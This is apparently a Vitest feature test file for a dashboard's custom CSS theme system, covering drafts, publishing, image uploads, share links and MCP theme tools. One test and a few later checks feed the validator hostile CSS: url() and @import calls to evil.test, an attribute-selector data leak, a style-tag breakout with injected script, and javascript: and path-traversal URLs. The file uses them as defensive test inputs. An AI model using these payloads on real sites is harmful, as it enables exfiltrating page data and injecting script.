/**
 * tests/Feature/DashboardThemeTest.php.
 *
 * The root view (app.blade.php) is src/app/layout.tsx here, so the handler's HTML shell doesn't
 * carry the theme's two style tags or `data-theme-appearance`. themeHead() builds those
 * from the page's workspaceTheme prop with workspaceThemeHead(), the function layout.tsx renders, and
 * the assertSee checks run on it.
 */
import { expect, test } from 'vitest';
import { Activity } from '@/server/models/Activity';
import { ThemeShare } from '@/server/models/ThemeShare';
import type { User } from '@/server/models/User';
import type { Workspace } from '@/server/models/Workspace';
import { config as configValue } from '@/server/laravel/config';
import { dashboardTheme } from '@/server/support/Theme/DashboardTheme';
import { ThemeCss } from '@/server/support/Theme/ThemeCss';
import { themeSharing } from '@/server/support/Theme/ThemeSharing';
import { themeTemplates } from '@/server/support/Theme/ThemeTemplates';
import { themeBridgeCss } from '@/ui/lib/themeBridge';
import { workspaceThemeHead } from '@/ui/lib/workspaceThemeHead';
import { UserFactory, WorkspaceFactory } from '@tests/factories';
import { actingAs, config, get, mcpCall, mcpKey, pestTest, Storage, UploadedFile, type AssertableInertia, type TestResponse } from '@tests/harness';
import { logout } from '@tests/Support/Socialite';

const ownerOf = async (workspace: Workspace) => (await workspace.related<User>('owner'))!;

function themeUrl(workspace: Workspace, path = ''): string {
    return `${workspace.url()}/settings/theme${path}`;
}

async function themeMember(workspace: Workspace, role: string): Promise<User> {
    const user = await UserFactory.new().create();
    await workspace.members().attach(user, { role });
    return user;
}

async function fresh(workspace: Workspace): Promise<Workspace> {
    return (await workspace.fresh())!;
}

/** What layout.tsx renders into the head for this page: the theme's style tags and the html element's data-theme-appearance. */
function themeHead(res: TestResponse): string {
    // The values come from the function src/app/layout.tsx renders, so a change there shows here.
    const { appearance, bridge, style } = workspaceThemeHead(res.inertiaProps('workspaceTheme'));
    const html = appearance ? `<html data-theme-appearance="${appearance}">` : '<html>';
    const bridgeTag = bridge !== null ? `<style id="workspace-theme-bridge">${bridge}</style>` : '';
    return html + bridgeTag + (style !== null ? `<style id="workspace-theme">${style}</style>` : '');
}

function sees(res: TestResponse, value: string): TestResponse {
    expect(themeHead(res)).toContain(value);
    return res;
}

function doesntSee(res: TestResponse, value: string): TestResponse {
    expect(themeHead(res)).not.toContain(value);
    return res;
}

test('a draft shows only to the person editing it, and publishing shows it to everyone', async () => {
    const workspace = await WorkspaceFactory.new().create();
    const owner = await ownerOf(workspace);
    const member = await themeMember(workspace, 'member');
    const css = 'html:root { --ds-accent: #1621d1; }\n';

    (await actingAs(owner).put(themeUrl(workspace, '/draft'), { css })).assertSessionHasNoErrors();

    let res = await actingAs(owner).get(`${workspace.url()}/machines`);
    sees(res, '<style id="workspace-theme">');
    sees(res, '--ds-accent: #1621d1');
    res.assertInertia((page: AssertableInertia) => page.where('workspaceTheme.draft', true).where('workspaceTheme.published', false));
    res = await actingAs(member).get(`${workspace.url()}/machines`);
    doesntSee(res, 'workspace-theme');
    res.assertInertia((page: AssertableInertia) => page.where('workspaceTheme.css', null).where('workspaceTheme.draft', false));

    (await actingAs(owner).post(themeUrl(workspace, '/publish'))).assertSessionHasNoErrors();
    expect((await fresh(workspace)).theme_css).toBe(css);
    expect((await fresh(workspace)).theme_draft_css).toBeNull();
    expect(await Activity.query().where('action', 'workspace.theme_publish').exists()).toBe(true);

    res = await actingAs(member).get(`${workspace.url()}/machines`);
    sees(res, '--ds-accent: #1621d1');
    res.assertInertia((page: AssertableInertia) => page.where('workspaceTheme.css', css).where('workspaceTheme.published', true));

    res = await actingAs(member).get(`${workspace.url()}/machines?theme=off`);
    doesntSee(res, 'workspace-theme');
    res.assertInertia((page: AssertableInertia) => page.where('workspaceTheme.off', true));
    doesntSee(await actingAs(member).get(`${workspace.url()}/machines`), 'workspace-theme');
    sees(await actingAs(member).get(`${workspace.url()}/machines?theme=on`), 'workspace-theme');

    (await actingAs(owner).delete(themeUrl(workspace))).assertSessionHasNoErrors();
    expect((await fresh(workspace)).theme_css).toBeNull();
    expect(await Activity.query().where('action', 'workspace.theme_off').exists()).toBe(true);
});

test('a themed dashboard renders the token bridge before the theme CSS', async () => {
    const workspace = await WorkspaceFactory.new().create();
    const owner = await ownerOf(workspace);
    const css =
        "@import url('https://fonts.googleapis.com/css2?family=Space+Grotesk&display=swap');\n" +
        'html:root { --ds-text: #2e3440; --ds-sidebar: #d8dee9; --ds-frame: #e5e9f0; --ds-card: #eceff4; --ds-border: #d8dee9; --ds-accent: #5e81ac; --ds-primary-bg: #5e81ac; --ds-primary-bg-hover: #4c6f99; --ds-primary-text: #eceff4; }\n' +
        'html.dark { --ds-text: #eceff4; --ds-sidebar: #242933; --ds-frame: #2e3440; --ds-card: #3b4252; --ds-border: #4c566a; --ds-accent: #88c0d0; --ds-primary-bg: #88c0d0; --ds-primary-bg-hover: #6da7b8; --ds-primary-text: #2e3440; }\n' +
        ':root { --dash-bg-main: #123456; }\n';

    (await actingAs(owner).put(themeUrl(workspace, '/draft'), { css })).assertSessionHasNoErrors();

    const head = themeHead(await actingAs(owner).get(`${workspace.url()}/machines`));
    let at = 0;
    for (const value of [
        '<style id="workspace-theme-bridge">',
        '--dash-fg-primary: var(--ds-text);',
        '--dash-bg-sidebar: var(--ds-sidebar);',
        '--dash-bg-main: var(--ds-frame);',
        '--dash-edge-card: var(--ds-border);',
        '--dash-blue: var(--ds-accent);',
        '--dash-blue-text: var(--ds-primary-text);',
        '--dash-blue-from: var(--ds-primary-bg);',
        '--dash-blue-to: var(--ds-primary-bg);',
        '--dash-blue-hover-from: var(--ds-primary-bg-hover);',
        '--dash-blue-hover-to: var(--ds-primary-bg-hover);',
        '<style id="workspace-theme">',
        "@import url('https://fonts.googleapis.com/css2?family=Space+Grotesk&display=swap');",
        'html.dark { --ds-text: #eceff4; --ds-sidebar: #242933;',
        ':root { --dash-bg-main: #123456; }',
    ]) {
        const found = head.indexOf(value, at);
        expect(found, value).toBeGreaterThanOrEqual(at);
        at = found + value.length;
    }
});

test('a theme that only sets a few colours leaves the other dashboard tokens alone', async () => {
    const workspace = await WorkspaceFactory.new().create();
    const owner = await ownerOf(workspace);

    (await actingAs(owner).put(themeUrl(workspace, '/draft'), { css: 'html:root { --ds-accent: #00cc88; }\n' })).assertSessionHasNoErrors();

    const res = await actingAs(owner).get(`${workspace.url()}/machines`);
    sees(res, '<style id="workspace-theme-bridge">');
    sees(res, '--dash-blue: var(--ds-accent);');
    doesntSee(res, '--dash-bg-main:');
    doesntSee(res, '--dash-blue-from:');
    doesntSee(res, '--dash-blue-text:');
});

test('buttons follow the card colour when a theme sets no button colour', () => {
    const bridge = themeBridgeCss('html:root { --ds-card: #111111; }');
    expect(bridge).toContain('--dash-button-from: var(--ds-button-bg, var(--ds-card));');
    expect(bridge).toContain('--dash-bg-control: var(--ds-button-bg, var(--ds-card));');
    expect(bridge).not.toContain('--dash-bg-main:');
});

test('secondary buttons take the button text colour a theme sets', () => {
    const bridge = themeBridgeCss('html:root { --ds-button-bg: #151515; --ds-button-text: #ffffff; }');
    expect(bridge).toContain('--dash-button-from: var(--ds-button-bg, var(--ds-card));');
    expect(bridge).toContain('--dash-button-text: var(--ds-button-text, var(--ds-text));');
});

test('the token bridge is not rendered without a workspace theme', async () => {
    const workspace = await WorkspaceFactory.new().create();
    const res = await actingAs(await ownerOf(workspace)).get(`${workspace.url()}/machines`);
    res.assertOk();
    doesntSee(res, 'workspace-theme-bridge');
});

test('the theme page starts from the draft, lists the templates, and is only for people who manage settings', async () => {
    const workspace = await WorkspaceFactory.new().create();
    const owner = await ownerOf(workspace);
    await actingAs(owner).put(themeUrl(workspace, '/draft'), { css: 'html:root { --ds-text: #000; }' });

    (await actingAs(owner).get(themeUrl(workspace)))
        .assertOk()
        .assertInertia((page: AssertableInertia) =>
            page
                .component('workspace/settings/Theme')
                .where('css', 'html:root { --ds-text: #000; }\n')
                .where('hasDraft', true)
                .where('templates.0.key', 'starter')
                .has('templates', themeTemplates().all().length),
        );

    const member = await themeMember(workspace, 'member');
    (await actingAs(member).get(themeUrl(workspace))).assertForbidden();
    (await actingAs(member).put(themeUrl(workspace, '/draft'), { css: 'a{}' })).assertForbidden();
    (await actingAs(member).post(themeUrl(workspace, '/publish'))).assertForbidden();
});

pestTest(
    'CSS that could leak the page or break out of its tag is refused',
    {
        'an import': ['@import "https://evil.test/x.css";'],
        'an image from another site': ['body { background: url(https://evil.test/leak?x=1); }'],
        'a protocol-relative address': ["input[value^='a'] { background-image: url('//evil.test/a'); }"],
        'an escaped url()': ['body { background: \\75 rl(https://evil.test/a); }'],
        'an escaped host': ['body { background: url(https:\\2f\\2f evil.test/a); }'],
        'image-set with a string': ['body { background-image: image-set("https://evil.test/a.png" 1x); }'],
        'a closing style tag': ['a { color: red; } </style><script>alert(1)</script>'],
        javascript: ['a { background: url(javascript:alert(1)); }'],
        'an import from another site, behind a comment': ['@import/**/url("https://evil.test/y.css");'],
        'too big': ['a { color: red; }'.repeat(3000)],
        'a page on this panel, called as the viewer': ["body { background: url('/settings/members?leak=1'); }"],
        'a panel page as a relative address': ['body { background: url(logout); }'],
        'an uploaded image with a query string': ['body { background: url(/storage/workspace-themes/1/a.png?x=1); }'],
        'a path that climbs out of the image folders': ['body { background: url(/storage/workspace-themes/../../settings); }'],
        'an @import from this panel': ['@import url(/storage/workspace-themes/1/a.png);'],
        'image-set with a panel page': ['body { background-image: image-set("/workspaces" 1x); }'],
    },
    async (css: string) => {
        const workspace = await WorkspaceFactory.new().create();

        (await actingAs(await ownerOf(workspace)).put(themeUrl(workspace, '/draft'), { css })).assertSessionHasErrors('css');
        expect((await fresh(workspace)).theme_draft_css).toBeNull();
    },
);

test('templates, data URIs, panel images and font files from font hosts are allowed', () => {
    for (const template of themeTemplates().all()) {
        expect(ThemeCss.problem(template.css)).toBeNull();
    }

    expect(
        ThemeCss.problem(
            [
                "@import url('https://fonts.googleapis.com/css2?family=Space+Grotesk:wght@400;500&display=swap');",
                "@font-face { font-family: Brand; src: url(https://fonts.gstatic.com/s/brand/v1/a.woff2) format('woff2'); }",
                "[data-theme-part='sidebar'] { background-image: url(\"data:image/svg+xml,%3Csvg xmlns='http://www.w3.org/2000/svg'/%3E\"), url(/images/logo.png); }",
                '.ds-pill::before { content: "\\2192"; }',
                '.ds-tile { background: url(#grain), image-set(url(/storage/theme-shares/abc123def456/sky.webp) 1x); }',
            ].join('\n'),
        ),
    ).toBeNull();
});

test('Ask AI and MCP clients try a theme as a draft, start from a template, and publish it', async () => {
    config({ 'mcp.groups': ['App\\Mcp\\Tools\\ThemeTools'] });
    const workspace = await WorkspaceFactory.new().create();
    const key = await mcpKey(workspace);

    const read = await mcpCall(workspace, key, 'get_dashboard_theme');
    const data = read.data as { editing: string; guide: string; templates: { key: string }[] };
    expect(read.error).toBe(false);
    expect(data.editing).toBe('standard look');
    expect(data.guide).toContain('--ds-accent');
    const keys = data.templates.map((t) => t.key);
    for (const k of ['catppuccin', 'nord', 'gruvbox']) expect(keys).toContain(k);

    const tried = await mcpCall(workspace, key, 'update_dashboard_theme', { template: 'catppuccin' });
    expect(tried.error).toBe(false);
    expect((await fresh(workspace)).theme_draft_css).toContain('#cba6f7');
    expect((await fresh(workspace)).theme_css).toBeNull();

    const refused = await mcpCall(workspace, key, 'update_dashboard_theme', { css: 'body { background: url(https://evil.test/a); }' });
    expect(refused.error).toBe(true);
    expect(refused.text).toContain('evil.test');
    expect((await fresh(workspace)).theme_draft_css).toContain('#cba6f7');

    const edited = await mcpCall(workspace, key, 'update_dashboard_theme', { changes: [{ find: '--ds-accent: #cba6f7;', replace: '--ds-accent: #00cc88;' }] });
    expect(edited.error).toBe(false);
    expect((await fresh(workspace)).theme_draft_css).toContain('--ds-accent: #00cc88;');
    expect((await fresh(workspace)).theme_draft_css).toContain('#11111b');
    const missed = await mcpCall(workspace, key, 'update_dashboard_theme', { changes: [{ find: 'nothing like this', replace: 'x' }] });
    expect(missed.error).toBe(true);
    expect(missed.text).toContain('nowhere');

    await mcpCall(workspace, key, 'update_dashboard_theme', { css: 'html:root { --ds-accent: #ff0066; }' });
    const published = await mcpCall(workspace, key, 'publish_dashboard_theme');
    expect(published.error).toBe(false);
    expect((await fresh(workspace)).theme_css).toContain('#ff0066');
    expect((await fresh(workspace)).theme_draft_css).toBeNull();

    expect((await mcpCall(workspace, key, 'publish_dashboard_theme')).error).toBe(true);
});

test('people who can’t manage settings can’t change the theme over MCP', async () => {
    config({ 'mcp.groups': ['App\\Mcp\\Tools\\ThemeTools'] });
    const workspace = await WorkspaceFactory.new().create();
    const member = await themeMember(workspace, 'member');

    const result = await mcpCall(workspace, await mcpKey(workspace, member), 'update_dashboard_theme', { template: 'paper' });
    expect(result.error).toBe(true);
    expect((await fresh(workspace)).theme_draft_css).toBeNull();
});

test('images uploaded for a theme can be used as backgrounds, and only by people who manage settings', async () => {
    Storage.fake('public');
    const workspace = await WorkspaceFactory.new().create();
    const owner = await ownerOf(workspace);

    (await actingAs(owner).call('POST', themeUrl(workspace, '/images'), {}, {}, { image: UploadedFile.fake().image('Sky Line.jpg', 1600, 900) })).assertSessionHasNoErrors();
    (await actingAs(owner).call('POST', themeUrl(workspace, '/images'), {}, {}, { image: UploadedFile.fake().create('evil.svg', 2, 'image/svg+xml') })).assertSessionHasErrors('image');

    const images = dashboardTheme().images(workspace);
    expect(images).toHaveLength(1);
    expect(images[0].name.startsWith('sky-line-')).toBe(true);
    // The fake writes PNG bytes whatever the name, and the stored extension follows the content.
    expect(images[0].name.endsWith('.png')).toBe(true);
    expect(images[0].url.startsWith(`/storage/workspace-themes/${workspace.id}/`)).toBe(true);
    expect(await Activity.query().where('action', 'workspace.theme_image').exists()).toBe(true);

    const css = `[data-theme-part='content'] { background: url(${images[0].url}) center / cover; }`;
    expect(ThemeCss.problem(css)).toBeNull();
    expect(ThemeCss.problem(`body { background: url(${String(configValue('app.url')).replace(/\/+$/, '')}${images[0].url}); }`)).toBeNull();

    (await actingAs(owner).get(themeUrl(workspace))).assertInertia((page: AssertableInertia) => page.where('images.0.name', images[0].name));

    const member = await themeMember(workspace, 'member');
    (await actingAs(member).call('POST', themeUrl(workspace, '/images'), {}, {}, { image: UploadedFile.fake().image('a.png') })).assertForbidden();
    (await actingAs(member).delete(themeUrl(workspace, `/images/${images[0].name}`))).assertForbidden();

    (await actingAs(owner).delete(themeUrl(workspace, `/images/${images[0].name}`))).assertSessionHasNoErrors();
    expect(dashboardTheme().images(workspace)).toEqual([]);
});

test('a palette of a few colours becomes a whole theme, and a dark-only palette keeps the dashboard dark', async () => {
    config({ 'mcp.groups': ['App\\Mcp\\Tools\\ThemeTools'] });
    const workspace = await WorkspaceFactory.new().create();

    const result = await mcpCall(workspace, await mcpKey(workspace), 'update_dashboard_theme', {
        palette: { dark: { background: '#050805', text: '#39d353', accent: '#39d353' }, font: 'Geist Mono' },
        extra_css: "[data-theme-part='sidebar'] { border-right: 1px solid var(--ds-border); }",
    });
    expect(result.error).toBe(false);

    const css = String((await fresh(workspace)).theme_draft_css ?? '');
    expect(css).toContain('--theme-appearance: dark;');
    expect(css).toContain("--font-ui: 'Geist Mono'");
    expect(css).toContain('--ds-primary-text: #0a0a0a;');
    expect(css).toContain('--ds-chart: #39d353;');
    expect(css).toContain("[data-theme-part='sidebar']");
    expect(css).not.toContain('html:root {\n    --ds-panel');
    expect(css.split('--ds-').length - 1).toBeGreaterThan(70);
    expect(ThemeCss.problem(css)).toBeNull();

    sees(await actingAs(await ownerOf(workspace)).get(`${workspace.url()}/machines`), 'data-theme-appearance="dark"');

    const bad = await mcpCall(workspace, await mcpKey(workspace), 'update_dashboard_theme', { palette: { light: { background: 'red', text: '#000', accent: '#00f' } } });
    expect(bad.error).toBe(true);
    expect(bad.text).toContain('hex');
});

test('a theme shared as a link shows publicly and others add it, images and all, as their draft', async () => {
    Storage.fake('public');
    const from = await WorkspaceFactory.new().create({ name: 'Acme' });
    const fromOwner = await ownerOf(from);
    await actingAs(fromOwner).call('POST', themeUrl(from, '/images'), {}, {}, { image: UploadedFile.fake().image('sky.jpg', 600, 400) });
    const image = dashboardTheme().images(from)[0];
    const css = `html:root { --ds-accent: #cba6f7; }\n[data-theme-part='content'] { background: url(${image.url}) center / cover; }\n`;

    (await actingAs(fromOwner).post(themeUrl(from, '/shares'), { name: 'Acme night', css })).assertSessionHasNoErrors();
    const share = await ThemeShare.query().sole();
    expect(share.css).toContain(`/storage/theme-shares/${share.token}/`);
    expect(share.css).not.toContain('workspace-themes');
    expect(await Activity.query().where('action', 'workspace.theme_share').exists()).toBe(true);
    Storage.disk('public').assertExists(`theme-shares/${share.token}/${image.name}`);

    await logout();
    (await get(`/themes/${share.token}`))
        .assertOk()
        .assertInertia((page: AssertableInertia) =>
            page.component('themes/Show').where('theme.name', 'Acme night').where('theme.preview.light.accent', '#cba6f7').where('signedIn', false),
        );
    (await get(`https://serveros.test/themes/${share.token}/add`)).assertRedirectContains('/login');
    (await get('/themes/nosuchtheme1')).assertNotFound();

    const to = await WorkspaceFactory.new().create({ name: 'Other' });
    const toOwner = await ownerOf(to);
    (await actingAs(toOwner).get(`/themes/${share.token}`)).assertInertia((page: AssertableInertia) => page.where('workspaces', [{ slug: to.slug, name: 'Other' }]));
    (await actingAs(toOwner).post(`/themes/${share.token}/import`, { workspace: to.slug })).assertRedirect(`${to.url()}/settings/theme`);

    const draft = String((await fresh(to)).theme_draft_css ?? '');
    expect(draft).toContain('#cba6f7');
    expect(draft).toContain(`/storage/workspace-themes/${to.id}/`);
    expect((await fresh(to)).theme_css).toBeNull();
    expect((await share.fresh())!.imports).toBe(1);
    expect(dashboardTheme().images(to)).toHaveLength(1);

    const outsider = await UserFactory.new().create();
    (await actingAs(outsider).post(`/themes/${share.token}/import`, { workspace: to.slug })).assertForbidden();

    (await actingAs(fromOwner).delete(themeUrl(from, `/shares/${share.id}`))).assertSessionHasNoErrors();
    expect(await ThemeShare.query().count()).toBe(0);
    Storage.disk('public').assertMissing(`theme-shares/${share.token}/${image.name}`);
    (await get(`/themes/${share.token}`)).assertNotFound();
});

test('a theme comes in from a pasted link or a .css file, and bad ones are refused', async () => {
    const from = await WorkspaceFactory.new().create();
    const share = await themeSharing().share(from, await ownerOf(from), 'Shared', 'html:root { --ds-accent: #00cc88; }');
    const to = await WorkspaceFactory.new().create();
    const toOwner = await ownerOf(to);

    (await actingAs(toOwner).post(themeUrl(to, '/import'), { link: share.url() })).assertSessionHasNoErrors();
    expect((await fresh(to)).theme_draft_css).toContain('#00cc88');

    (await actingAs(toOwner).call('POST', themeUrl(to, '/import'), {}, {}, { file: UploadedFile.fake().createWithContent('mine.css', 'html.dark { --ds-accent: #ff6600; }') })).assertSessionHasNoErrors();
    expect((await fresh(to)).theme_draft_css).toContain('#ff6600');

    (await actingAs(toOwner).post(themeUrl(to, '/import'), { link: 'https://serveros.test/themes/doesnotexist' })).assertSessionHasErrors('link');
    (await actingAs(toOwner).call('POST', themeUrl(to, '/import'), {}, {}, { file: UploadedFile.fake().createWithContent('evil.css', '@import url(https://evil.test/x.css);') })).assertSessionHasErrors('file');

    const member = await themeMember(to, 'member');
    (await actingAs(member).post(themeUrl(to, '/import'), { link: share.url() })).assertForbidden();
    (await actingAs(member).post(themeUrl(to, '/shares'), { name: 'x', css: 'a{}' })).assertForbidden();
});
